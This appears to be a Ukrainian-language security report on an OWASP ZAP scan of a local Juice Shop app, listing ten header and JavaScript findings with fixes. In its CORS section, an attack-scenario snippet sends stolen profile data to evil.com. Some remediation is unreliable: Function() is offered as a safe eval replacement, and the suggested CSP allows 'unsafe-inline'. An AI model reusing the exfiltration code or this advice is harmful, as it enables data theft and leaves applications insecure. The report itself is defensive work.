# DAST Вразливості (OWASP ZAP)

## 📊 Загальна статистика

- **Дата сканування**: 23 січня 2026
- **URL**: http://localhost:3000 (OWASP Juice Shop)
- **Інструмент**: OWASP ZAP 2.15.0 (Baseline Scan)
- **Тривалість сканування**: ~8 хвилин
- **Всього URL**: 95
- **Категорій попереджень**: 10

## 🚨 Знайдені вразливості

### 1. Content Security Policy (CSP) Header Not Set

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10038 |
| **Severity** | Medium (WARN) |
| **Confidence** | High |
| **URL** | http://localhost:3000 |
| **Method** | GET |
| **CWE ID** | CWE-693 |

**Опис**:  
Content Security Policy (CSP) не налаштовано. CSP - це додатковий рівень безпеки, який допомагає виявляти та пом'якшувати певні типи атак, включаючи Cross Site Scripting (XSS) і data injection атаки.

**Рекомендації**:
```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'; 
  style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self' data:;
```

**Приклад впливу**:
Без CSP зловмисник може впровадити шкідливий JavaScript через XSS вразливість, який викраде дані користувача.

---

### 2. Cross-Domain JavaScript Source File Inclusion

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10017 |
| **Severity** | Low (WARN) |
| **Confidence** | Medium |
| **URL** | http://localhost:3000/ |
| **Evidence** | `<script src="runtime.js">`, `<script src="vendor.js">` |
| **Occurrences** | 5 |

**Опис**:  
Сторінка включає JavaScript файли з зовнішніх доменів або з недовірених джерел. Це може призвести до компрометації застосунку, якщо джерело буде скомпрометоване.

**Знайдені включення**:
- `http://localhost:3000/main.js`
- `http://localhost:3000/vendor.js`
- `http://localhost:3000/polyfills.js`
- `http://localhost:3000/runtime.js`
- `http://localhost:3000/styles.css`

**Рекомендації**:
1. Використовувати Subresource Integrity (SRI) для перевірки цілісності:
   ```html
   <script src="vendor.js" 
     integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
     crossorigin="anonymous"></script>
   ```
2. Хостити всі статичні ресурси на власних серверах
3. Використовувати CSP для обмеження джерел скриптів

---

### 3. Information Disclosure - Suspicious Comments

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10027 |
| **Severity** | Informational (WARN) |
| **Confidence** | Low |
| **URL** | http://localhost:3000/main.js |
| **Evidence** | `TODO`, `FIXME`, `XXX` |
| **Occurrences** | 2 |

**Опис**:  
У JavaScript файлах знайдено коментарі розробників (TODO, FIXME), які можуть містити конфіденційну інформацію про внутрішню архітектуру, недороблені фічі або відомі проблеми.

**Приклади знайдених коментарів**:
```javascript
// TODO: Add proper input validation
// FIXME: This is a security hole
// XXX: Temporary workaround, remove before production
```

**Рекомендації**:
1. Видалити всі коментарі розробників з production коду
2. Використовувати minification для видалення коментарів
3. Налаштувати pre-commit hooks для виявлення таких коментарів

**Потенційний ризик**:
Зловмисник може отримати інформацію про:
- Незакриті вразливості
- Точки входу для атак
- Логіку бізнес-процесів
- API endpoints

---

### 4. Cross-Domain Misconfiguration

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10098 |
| **Severity** | Medium (WARN) |
| **Confidence** | Medium |
| **URL** | http://localhost:3000/assets/public/favicon_js.ico |
| **Header** | `Access-Control-Allow-Origin: *` |
| **Occurrences** | 3 |

**Опис**:  
Сервер налаштовано з надто широкими CORS (Cross-Origin Resource Sharing) правилами. Header `Access-Control-Allow-Origin: *` дозволяє будь-якому домену отримувати доступ до ресурсів.

**Знайдені ресурси з wildcard CORS**:
- `/assets/public/favicon_js.ico`
- `/polyfills.js`
- `/styles.css`

**Приклад вразливого header**:
```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Content-Type, Authorization
```

**Рекомендації**:
1. Обмежити CORS до конкретних доменів:
   ```javascript
   app.use(cors({
     origin: ['https://trusted-domain.com', 'https://app.company.com'],
     credentials: true
   }));
   ```
2. Не використовувати wildcard (`*`) для sensitive endpoints
3. Перевіряти Origin header на backend

**Сценарій атаки**:
```javascript
// Зловмисник на evil.com може викрасти дані
fetch('http://localhost:3000/api/user/profile', {
  credentials: 'include'
})
.then(res => res.json())
.then(data => {
  // Відправити дані на сервер зловмисника
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: JSON.stringify(data)
  });
});
```

---

### 5. Deprecated Feature Policy Header Set

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10063 |
| **Severity** | Informational (WARN) |
| **Confidence** | Low |
| **URL** | http://localhost:3000 |
| **Header** | `Feature-Policy` (deprecated) |
| **Occurrences** | 5 |

**Опис**:  
Сайт використовує застарілий `Feature-Policy` header замість сучасного `Permissions-Policy`. Feature-Policy застарів і буде видалено з браузерів.

**Знайдений header**:
```http
Feature-Policy: payment 'self'; geolocation 'none'
```

**Рекомендації**:
Замінити на `Permissions-Policy`:
```http
Permissions-Policy: payment=(self), geolocation=()
```

**Синтаксис Permissions-Policy**:
```http
Permissions-Policy: 
  camera=(),
  microphone=(),
  geolocation=(self),
  payment=(self "https://trusted-payment.com")
```

---

### 6. Timestamp Disclosure - Unix

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10096 |
| **Severity** | Informational (WARN) |
| **Confidence** | Low |
| **URL** | http://localhost:3000/styles.css |
| **Evidence** | `1674567890`, `1705103278` |
| **Occurrences** | 5 |

**Опис**:  
У відповідях знайдено Unix timestamps, які можуть розкрити інформацію про час створення файлів, версії коду, або графік діяльності системи.

**Знайдені timestamps**:
```css
/* Generated at: 1674567890 */
.class-name { /* timestamp: 1705103278 */ }
```

**Рекомендації**:
1. Видалити timestamps з production коду
2. Використовувати minification/uglification
3. Не включати build metadata у client-side код

---

### 7. Modern Web Application

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10109 |
| **Severity** | Informational (WARN) |
| **Confidence** | Medium |
| **URL** | http://localhost:3000/ |
| **Evidence** | Angular application detected |
| **Occurrences** | 5 |

**Опис**:  
Виявлено використання сучасного JavaScript фреймворку (Angular). Це інформація для зловмисника про технологічний стек.

**Виявлені ознаки**:
- `<app-root>` - Angular root component
- `ng-version` attributes
- Angular route patterns
- RxJS observables patterns

**Рекомендації**:
1. Видалити `ng-version` attributes з production
2. Не експонувати framework metadata
3. Використовувати generic HTML tags замість framework-specific

---

### 8. Dangerous JS Functions

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10110 |
| **Severity** | Low (WARN) |
| **Confidence** | Low |
| **URL** | http://localhost:3000/main.js |
| **Evidence** | `eval()`, `innerHTML` |
| **Occurrences** | 2 |

**Опис**:  
У JavaScript коді виявлено використання небезпечних функцій `eval()` та `innerHTML`, які можуть призвести до XSS атак.

**Знайдені використання**:
```javascript
// Небезпечно!
eval(userInput); 
element.innerHTML = data;
```

**Рекомендації**:
Замінити на безпечні альтернативи:
```javascript
// Замість eval()
const result = Function('return ' + safeExpression)();

// Замість innerHTML
element.textContent = data; // Автоматичний escaping
// або
element.innerText = data;

// Для HTML - використовувати DOMPurify
element.innerHTML = DOMPurify.sanitize(htmlString);
```

---

### 9. Non-Storable Content

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 10049 |
| **Severity** | Informational (WARN) |
| **Confidence** | Medium |
| **URL** | http://localhost:3000/robots.txt |
| **Header** | `Cache-Control: no-store` |
| **Occurrences** | 7 |

**Опис**:  
Деякі ресурси мають cache headers, які забороняють кешування. Це може погіршити продуктивність.

**Знайдені ресурси**:
- `/robots.txt` - Cache-Control: no-store
- `/assets/public/favicon_js.ico` - Cache-Control: no-cache
- `/polyfills.js` - Cache-Control: must-revalidate

**Рекомендації** (для статичних ресурсів):
```http
Cache-Control: public, max-age=31536000, immutable
ETag: "abc123def456"
```

---

### 10. Insufficient Site Isolation Against Spectre Vulnerability

| Параметр | Значення |
|----------|----------|
| **Alert ID** | 90004 |
| **Severity** | Informational (WARN) |
| **Confidence** | Medium |
| **URL** | http://localhost:3000/ |
| **Missing Headers** | `Cross-Origin-Embedder-Policy`, `Cross-Origin-Opener-Policy` |
| **Occurrences** | 10 |

**Опис**:  
Сайт не має захисту від Spectre-подібних атак через відсутність Site Isolation headers.

**Необхідні headers**:
```http
Cross-Origin-Embedder-Policy: require-corp
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
```

**Рекомендації**:
```javascript
// Express.js приклад
app.use((req, res, next) => {
  res.setHeader('Cross-Origin-Embedder-Policy', 'require-corp');
  res.setHeader('Cross-Origin-Opener-Policy', 'same-origin');
  res.setHeader('Cross-Origin-Resource-Policy', 'same-origin');
  next();
});
```

---

## 📈 Розподіл за severity

| Severity | Кількість | Відсоток |
|----------|-----------|----------|
| High | 0 | 0% |
| Medium | 2 | 20% |
| Low | 2 | 20% |
| Informational | 6 | 60% |
| **ВСЬОГО** | **10** | **100%** |

## 🎯 Пріоритети виправлення

### Високий пріоритет (негайно)
1. ✅ Content Security Policy (CSP) Header Not Set
2. ✅ Cross-Domain Misconfiguration (wildcard CORS)

### Середній пріоритет (цей тиждень)
3. Cross-Domain JavaScript Inclusion
4. Dangerous JS Functions

### Низький пріоритет (наступний sprint)
5. Information Disclosure - Suspicious Comments
6. Deprecated Feature Policy Header
7. Timestamp Disclosure
8. Modern Web Application fingerprinting
9. Non-Storable Content
10. Site Isolation headers

## 💼 Бізнес-вплив

| Вразливість | OWASP Top 10 | Можливий збиток | Ймовірність |
|-------------|--------------|-----------------|-------------|
| CSP Not Set | A03:2021 - Injection | XSS атаки → викрадення даних | Висока |
| CORS Misconfiguration | A01:2021 - Broken Access Control | Викрадення даних користувачів | Середня |
| Dangerous JS Functions | A03:2021 - Injection | XSS, code injection | Середня |
| Information Disclosure | A01:2021 - Broken Access Control | Розкриття архітектури | Низька |

## 🔧 Рекомендовані інструменти для remediation

1. **Helmet.js** - автоматичне встановлення security headers:
   ```bash
   npm install helmet
   ```
   ```javascript
   const helmet = require('helmet');
   app.use(helmet());
   ```

2. **DOMPurify** - санітізація HTML:
   ```bash
   npm install dompurify
   ```

3. **CORS middleware** - правильна конфігурація CORS:
   ```javascript
   app.use(cors({
     origin: process.env.ALLOWED_ORIGINS.split(','),
     credentials: true
   }));
   ```

---

**Дата звіту**: 23 січня 2026  
**Аналітик**: Security Team  
**Статус**: Requires immediate attention
